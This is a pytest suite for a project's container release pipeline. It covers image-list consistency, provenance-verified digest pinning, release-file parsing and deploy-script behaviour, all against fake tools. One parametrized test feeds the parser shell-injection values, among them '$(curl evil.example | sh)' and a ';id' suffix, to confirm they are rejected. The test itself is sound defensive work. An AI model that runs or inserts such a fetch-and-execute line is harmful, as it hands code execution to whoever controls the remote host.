"""Reproducible delivery: CI-built images, verified, deployed by digest.

The Images workflow, ci.yml's image builds, release.py, both compose files and
deploy_release.sh each name the images; these tests hold them to one list.
release.py is driven against a fake registry and a fake `gh`, and the deploy
script against fake `docker` and `python3`, so every refusal is exercised
without a network or a daemon.
"""

import hashlib
import importlib.util
import json
import os
import re
import shutil
import stat
import subprocess
import sys
from datetime import datetime, timezone
from pathlib import Path

import pytest
import yaml

_ROOT = Path(__file__).resolve().parents[1]


def _load(name, rel_path):
    spec = importlib.util.spec_from_file_location(name, _ROOT / rel_path)
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


release = _load("sentinel_release_for_test", "scripts/deploy/release.py")
parity = _load("runtime_parity_for_test", "scripts/ci/check_runtime_parity.py")

COMMIT = "0123456789abcdef0123456789abcdef01234567"
REPO = "jayanth922/Sre-automation"
WORKFLOW_PATH = _ROOT / ".github/workflows/images.yml"
COMPOSE_FILES = (
    _ROOT / "infra/local/docker-compose.yaml",
    _ROOT / "services/edge_mcp_servers/docker-compose.yaml",
)
_PINNED_IMAGE = re.compile(r"^\$\{(SENTINEL_[A-Z0-9_]+_IMAGE):-[^}]+\}$")


def _workflow(path):
    document = yaml.safe_load(path.read_text())
    # YAML 1.1 reads the bare key `on` as True.
    document["on"] = document.pop(True, document.get("on"))
    return document


def _digest(name):
    return "sha256:" + hashlib.sha256(name.encode()).hexdigest()


def _pinned():
    return {
        image.env: f"ghcr.io/jayanth922/sentinel-{image.name}@{_digest(image.name)}"
        for image in release.IMAGES
    }


# --- One list of images, everywhere ------------------------------------------


def test_workflow_matrix_is_the_release_image_list():
    matrix = _workflow(WORKFLOW_PATH)["jobs"]["publish"]["strategy"]["matrix"]
    entries = {entry["image"]: entry for entry in matrix["include"]}
    assert set(entries) == {image.name for image in release.IMAGES}
    for name, entry in entries.items():
        assert (_ROOT / entry["file"]).is_file(), entry
        assert (_ROOT / entry["context"]).is_dir(), entry
        if name.startswith("edge-"):
            server = name.removeprefix("edge-")
            assert entry["context"] == "services/edge_mcp_servers"
            assert entry["file"] == (
                f"services/edge_mcp_servers/mcp_servers/{server}/Dockerfile"
            )


def test_ci_builds_every_published_image_on_pull_requests():
    jobs = _workflow(_ROOT / ".github/workflows/ci.yml")["jobs"]
    servers = jobs["images-edge"]["strategy"]["matrix"]["server"]
    edge = {image.name.removeprefix("edge-") for image in release.IMAGES}
    assert set(servers) == edge - {"api", "web"}
    platform = " ".join(
        step.get("run", "") for step in jobs["images-platform"]["steps"]
    )
    assert "-f infra/local/Dockerfile " in platform
    assert "-f infra/local/Dockerfile.dashboard" in platform


def _compose_pins():
    """compose variable -> {service: container_name}, across both stacks."""
    pins = {}
    for path in COMPOSE_FILES:
        services = yaml.safe_load(path.read_text())["services"]
        for service, spec in services.items():
            match = _PINNED_IMAGE.match(str(spec.get("image", "")))
            if match:
                pins.setdefault(match.group(1), {})[service] = spec["container_name"]
    return pins


def test_every_sentinel_built_service_is_pinned_by_its_release_variable():
    pins = _compose_pins()
    assert set(pins) == {image.env for image in release.IMAGES}
    for image in release.IMAGES:
        assert set(pins[image.env].values()) == set(image.containers + image.optional)
    # Every service that builds from this repository is one a release pins.
    for path in COMPOSE_FILES:
        for service, spec in yaml.safe_load(path.read_text())["services"].items():
            if "build" in spec:
                assert _PINNED_IMAGE.match(str(spec.get("image", ""))), service


def test_deploy_script_recreates_exactly_the_pinned_services():
    script = (_ROOT / "scripts/deploy/deploy_release.sh").read_text()
    named = set(
        re.findall(
            r"\b(?:mcp-[a-z0-9-]+|sre-agent-api|dashboard|temporal-worker)\b", script
        )
    )
    services = {service for pins in _compose_pins().values() for service in pins}
    assert services <= named


def test_variable_names_follow_the_image_names():
    assert release.Image("edge-k8s_real", ()).env == "SENTINEL_EDGE_K8S_REAL_IMAGE"
    assert release.Image("api", ()).repository("Jayanth922/Sre-automation") == (
        "jayanth922/sentinel-api"
    )


# --- The publishing workflow -------------------------------------------------


def test_workflow_publishes_on_push_only():
    triggers = _workflow(WORKFLOW_PATH)["on"]
    assert set(triggers) == {"push", "workflow_dispatch"}
    assert triggers["push"]["branches"] == ["**"]


def test_workflow_permissions_are_least_privilege():
    workflow = _workflow(WORKFLOW_PATH)
    assert workflow["permissions"] == {"contents": "read"}
    assert workflow["jobs"]["publish"]["permissions"] == {
        "contents": "read",
        "packages": "write",
        "id-token": "write",
        "attestations": "write",
    }
    assert _workflow(_ROOT / ".github/workflows/ci.yml")["permissions"] == {
        "contents": "read"
    }


def test_every_action_is_pinned_to_a_commit():
    lines = [line for line in WORKFLOW_PATH.read_text().splitlines() if "uses:" in line]
    assert len(lines) == 5
    for line in lines:
        assert re.search(r"uses: [\w./-]+@[0-9a-f]{40} # v\d", line), line


def test_workflow_attests_the_digest_it_pushed_from_this_commit():
    steps = _workflow(WORKFLOW_PATH)["jobs"]["publish"]["steps"]
    by_action = {step.get("uses", "").split("@")[0]: step for step in steps}
    assert by_action["actions/checkout"]["with"]["persist-credentials"] is False
    build = by_action["docker/build-push-action"]
    assert build["id"] == "build"
    assert build["with"]["provenance"] is False
    assert build["with"]["tags"].endswith(":sha-${{ github.sha }}")
    assert build["with"]["build-args"] == "SENTINEL_CODE_SHA=${{ github.sha }}"
    attest = by_action["actions/attest-build-provenance"]["with"]
    assert attest["subject-digest"] == "${{ steps.build.outputs.digest }}"
    assert attest["push-to-registry"] is True
    assert release.WORKFLOW == ".github/workflows/images.yml"


# --- Resolving a release -----------------------------------------------------


class FakeRegistry:
    """GHCR's token and manifest endpoints, optionally private."""

    def __init__(self, *, private=False, anonymous_status=401, digest=None):
        self.private = private
        self.anonymous_status = anonymous_status
        self.digest = digest
        self.calls = []

    def __call__(self, method, url, headers):
        self.calls.append((method, url, dict(headers)))
        if "/token?" in url:
            token = "member" if "Authorization" in headers else "anonymous"
            return 200, {}, json.dumps({"token": token}).encode()
        if self.private and headers["Authorization"] == "Bearer anonymous":
            return self.anonymous_status, {}, b""
        repository = url.split("/v2/")[1].split("/manifests/")[0]
        name = repository.split("/sentinel-")[1]
        assert url.endswith(f"/manifests/sha-{COMMIT}")
        assert "application/vnd.oci.image.index.v1+json" in headers["Accept"]
        return 200, {"docker-content-digest": self.digest or _digest(name)}, b""


class FakeGh:
    def __init__(self, *, returncode=0, results=None, missing=False):
        self.returncode = returncode
        self.results = results
        self.missing = missing
        self.commands = []

    def __call__(self, command, **kwargs):
        if self.missing:
            raise FileNotFoundError("gh")
        self.commands.append(command)
        results = self.results
        if results is None:
            certificate = {"sourceRepositoryDigest": COMMIT, "runInvocationURI": "run"}
            results = [
                {"verificationResult": {"signature": {"certificate": certificate}}}
            ]
        return subprocess.CompletedProcess(
            command, self.returncode, json.dumps(results), "no attestation matched"
        )


def _resolve(registry=None, gh=None, credential=None, commit=COMMIT):
    return release.resolve_release(
        commit,
        repo=REPO,
        transport=registry or FakeRegistry(),
        credential=credential or (lambda: None),
        run=gh or FakeGh(),
    )


def test_resolve_pins_every_image_by_a_verified_digest():
    gh = FakeGh()
    assert _resolve(gh=gh) == _pinned()
    assert len(gh.commands) == len(release.IMAGES)
    for command in gh.commands:
        assert command[:3] == ["gh", "attestation", "verify"]
        assert command[3].startswith("oci://ghcr.io/jayanth922/sentinel-")
        assert "@sha256:" in command[3]

        def flag(name):
            return command[command.index(name) + 1]

        assert flag("--repo") == REPO
        assert flag("--signer-workflow") == f"{REPO}/.github/workflows/images.yml"
        assert flag("--source-digest") == COMMIT
        assert flag("--format") == "json"
        assert "--deny-self-hosted-runners" in command


@pytest.mark.parametrize("commit", ["0123456", "main", COMMIT.upper(), COMMIT + "0"])
def test_resolve_refuses_anything_but_a_full_commit(commit):
    registry = FakeRegistry()
    with pytest.raises(release.ReleaseError, match="full commit SHA"):
        _resolve(registry=registry, commit=commit)
    assert registry.calls == []


@pytest.mark.parametrize(
    "gh, message",
    [
        (FakeGh(returncode=1), "provenance did not verify: no attestation matched"),
        (FakeGh(results=[]), "no verified attestation"),
        (
            FakeGh(
                results=[
                    {
                        "verificationResult": {
                            "signature": {
                                "certificate": {"sourceRepositoryDigest": "f" * 40}
                            }
                        }
                    }
                ]
            ),
            "was built from ffff",
        ),
        (FakeGh(missing=True), "GitHub CLI"),
    ],
)
def test_resolve_refuses_unverified_provenance(gh, message):
    with pytest.raises(release.ReleaseError, match=message):
        _resolve(gh=gh)


def test_resolve_points_at_the_workflow_when_an_image_is_missing():
    def missing(method, url, headers):
        if "/token?" in url:
            return 200, {}, b'{"token": "anonymous"}'
        return 404, {}, b""

    with pytest.raises(release.ReleaseError, match="images.yml"):
        _resolve(registry=missing)


@pytest.mark.parametrize(
    "digest", ["", "sha256:abc", "md5:" + "0" * 32, _digest("x").upper()]
)
def test_resolve_refuses_a_malformed_digest(digest):
    with pytest.raises(release.ReleaseError, match="no valid digest"):
        _resolve(registry=FakeRegistry(digest=digest or " "))


@pytest.mark.parametrize("anonymous_status", [401, 403, 404])
def test_private_packages_are_read_with_a_token(anonymous_status):
    registry = FakeRegistry(private=True, anonymous_status=anonymous_status)
    assert _resolve(registry=registry, credential=lambda: "pat") == _pinned()
    authenticated = [
        headers["Authorization"]
        for method, url, headers in registry.calls
        if "/token?" in url and "Authorization" in headers
    ]
    assert authenticated and all(value.startswith("Basic ") for value in authenticated)


def test_a_private_package_without_a_token_is_refused():
    registry = FakeRegistry(private=True)
    with pytest.raises(release.ReleaseError, match="private"):
        _resolve(registry=registry)


# --- The release file --------------------------------------------------------


def test_release_file_round_trips():
    now = datetime(2026, 12, 18, 12, tzinfo=timezone.utc)
    text = release.render_env(COMMIT, _pinned(), repo=REPO, now=now)
    assert release.parse_env(text) == {"SENTINEL_CODE_SHA": COMMIT, **_pinned()}


@pytest.mark.parametrize(
    "line",
    [
        "SENTINEL_API_IMAGE=$(curl evil.example | sh)",
        "SENTINEL_API_IMAGE=`id`",
        "SENTINEL_API_IMAGE=a b",
        'SENTINEL_API_IMAGE="quoted"',
        "SENTINEL_API_IMAGE=x;id",
        "export SENTINEL_API_IMAGE=x",
        "PATH=/tmp",
    ],
)
def test_release_file_refuses_anything_a_shell_would_expand(line):
    now = datetime(2026, 12, 18, tzinfo=timezone.utc)
    text = release.render_env(COMMIT, _pinned(), repo=REPO, now=now) + line + "\n"
    with pytest.raises(release.ReleaseError, match="not a plain assignment"):
        release.parse_env(text)


def test_release_file_must_name_every_image():
    text = "\n".join(f"{key}={value}" for key, value in _pinned().items())
    with pytest.raises(release.ReleaseError, match="SENTINEL_CODE_SHA"):
        release.parse_env(text)
    with pytest.raises(release.ReleaseError, match="SENTINEL_WEB_IMAGE"):
        release.parse_env(f"SENTINEL_CODE_SHA={COMMIT}\nSENTINEL_API_IMAGE=x\n")


# --- What is running ---------------------------------------------------------


def _states(**overrides):
    pinned = _pinned()
    states = {}
    for image in release.IMAGES:
        for container in image.containers + image.optional:
            states[container] = release.ContainerState(
                pinned[image.env], True, "healthy"
            )
    states.update(overrides)
    return states


def test_verify_running_accepts_the_release():
    assert release.verify_running(_pinned(), inspect=_states().get) == []


@pytest.mark.parametrize(
    "container, state, problem",
    [
        (
            "mcp-executor",
            release.ContainerState("sentinel/edge-executor_real:local", True, "none"),
            "runs sentinel/edge",
        ),
        (
            "sre-agent-api",
            release.ContainerState(_pinned()["SENTINEL_API_IMAGE"], False, "none"),
            "not running",
        ),
        (
            "sre-dashboard",
            release.ContainerState(_pinned()["SENTINEL_WEB_IMAGE"], True, "unhealthy"),
            "unhealthy",
        ),
        (
            "sre-dashboard",
            release.ContainerState(_pinned()["SENTINEL_WEB_IMAGE"], True, "starting"),
            "starting",
        ),
        (
            "sre-temporal-worker",
            release.ContainerState("old@sha256:" + "0" * 64, True, "none"),
            "runs old",
        ),
        ("mcp-k8s", None, "not found"),
        ("sre-agent-api", None, "not found"),
    ],
)
def test_verify_running_names_each_container_that_is_not_the_release(
    container, state, problem
):
    problems = release.verify_running(
        _pinned(), inspect=_states(**{container: state}).get
    )
    assert len(problems) == 1
    assert problems[0].startswith(f"{container}: {problem}")


def test_an_absent_optional_worker_is_not_a_failure():
    states = _states(**{"sre-temporal-worker": None})
    assert release.verify_running(_pinned(), inspect=states.get) == []


def test_parity_requires_the_released_commit():
    identity = {"code_sha": COMMIT, "fingerprint": "f", "file_count": 3}
    parity._compare(identity, dict(identity))
    parity._compare(identity, dict(identity), COMMIT)
    with pytest.raises(parity.RuntimeParityError, match="released"):
        parity._compare(identity, dict(identity), "f" * 40)


# --- The deploy and boot scripts ---------------------------------------------


def _executable(path, body):
    path.write_text("#!/usr/bin/env bash\n" + body)
    path.chmod(path.stat().st_mode | stat.S_IXUSR)


@pytest.fixture
def deploy(tmp_path):
    """deploy_release.sh in a scratch root, with docker and python3 faked."""
    root = tmp_path / "root"
    (root / "scripts/deploy").mkdir(parents=True)
    script = root / "scripts/deploy/deploy_release.sh"
    shutil.copy(_ROOT / "scripts/deploy/deploy_release.sh", script)
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    log = tmp_path / "calls.log"
    fake_release = tmp_path / "release.env"
    fake_release.write_text(
        release.render_env(COMMIT, _pinned(), repo=REPO, now=datetime.now(timezone.utc))
    )
    _executable(
        bin_dir / "python3",
        'echo "python3 $*" >> "$FAKE_LOG"\n'
        'case "$1" in\n'
        "  */release.py)\n"
        '    if [ "$2" = resolve ]; then cp "$FAKE_RELEASE" "$5"; exit 0; fi\n'
        '    exit "${FAKE_VERIFY_EXIT:-0}" ;;\n'
        "  */check_runtime_parity.py) exit 0 ;;\n"
        "  */mcp_server_tokens.py) exit 0 ;;\n"
        "esac\n"
        "exit 99\n",
    )
    _executable(
        bin_dir / "docker",
        'echo "docker $*" >> "$FAKE_LOG"\n'
        'case "$*" in\n'
        '  *" config --services") printf "%s\\n" redis sre-agent-api dashboard $FAKE_EXTRA ;;\n'
        "esac\n",
    )
    _executable(bin_dir / "sleep", "exit 0\n")

    def run(*, verify_exit=0, extra="", previous=None):
        record = root / ".sentinel-release.env"
        if previous:
            record.write_text(f"SENTINEL_CODE_SHA={previous}\n")
        env = {
            **os.environ,
            "PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}",
            "TMPDIR": str(tmp_path),
            "FAKE_LOG": str(log),
            "FAKE_RELEASE": str(fake_release),
            "FAKE_VERIFY_EXIT": str(verify_exit),
            "FAKE_EXTRA": extra,
        }
        env.pop("GHCR_TOKEN", None)
        completed = subprocess.run(
            ["bash", str(script), COMMIT],
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )
        calls = log.read_text().splitlines() if log.exists() else []
        return completed, calls, record

    return run


def test_deploy_records_the_release_only_after_it_verifies(deploy):
    completed, calls, record = deploy()
    assert completed.returncode == 0, completed.stderr
    assert release.parse_env(record.read_text())["SENTINEL_CODE_SHA"] == COMMIT
    ups = [call for call in calls if " up " in call]
    assert len(ups) == 2
    assert all("up -d --no-build --force-recreate" in call for call in ups)
    assert not any(" build" in call.replace("--no-build", "") for call in calls)
    assert sum(" pull " in call for call in calls) == 2
    # Profile off: no worker to deploy and no parity to check.
    assert not any("temporal-worker" in call for call in ups)
    assert not any("check_runtime_parity" in call for call in calls)


def test_deploy_checks_worker_parity_against_the_released_commit(deploy):
    completed, calls, _ = deploy(extra="temporal-worker")
    assert completed.returncode == 0, completed.stderr
    assert any(call.endswith("temporal-worker") for call in calls if " up " in call)
    assert any(
        "check_runtime_parity.py --expect-code-sha " + COMMIT in call for call in calls
    )


def test_a_failed_deploy_keeps_the_last_verified_release(deploy):
    previous = "f" * 40
    completed, _, record = deploy(verify_exit=1, previous=previous)
    assert completed.returncode == 1
    assert record.read_text() == f"SENTINEL_CODE_SHA={previous}\n"
    assert f"deploy_release.sh {previous}" in completed.stderr


def test_boot_restarts_the_recorded_release_without_building():
    boot = (_ROOT / "scripts/dev/codespace_boot.sh").read_text()
    assert "Sre-automation/platform" not in boot
    assert ".sentinel-release.env" in boot
    ups = [line for line in boot.splitlines() if " up -d" in line]
    assert len(ups) == 2 and all("--no-build" in line for line in ups)
    assert "verify-running" in boot


@pytest.mark.parametrize(
    "script", ["scripts/deploy/deploy_release.sh", "scripts/dev/codespace_boot.sh"]
)
def test_scripts_parse(script):
    subprocess.run(["bash", "-n", str(_ROOT / script)], check=True)


def test_the_release_file_is_never_committed():
    ignored = subprocess.run(
        ["git", "-C", str(_ROOT), "check-ignore", "-q", ".sentinel-release.env"],
        check=False,
    )
    assert ignored.returncode == 0
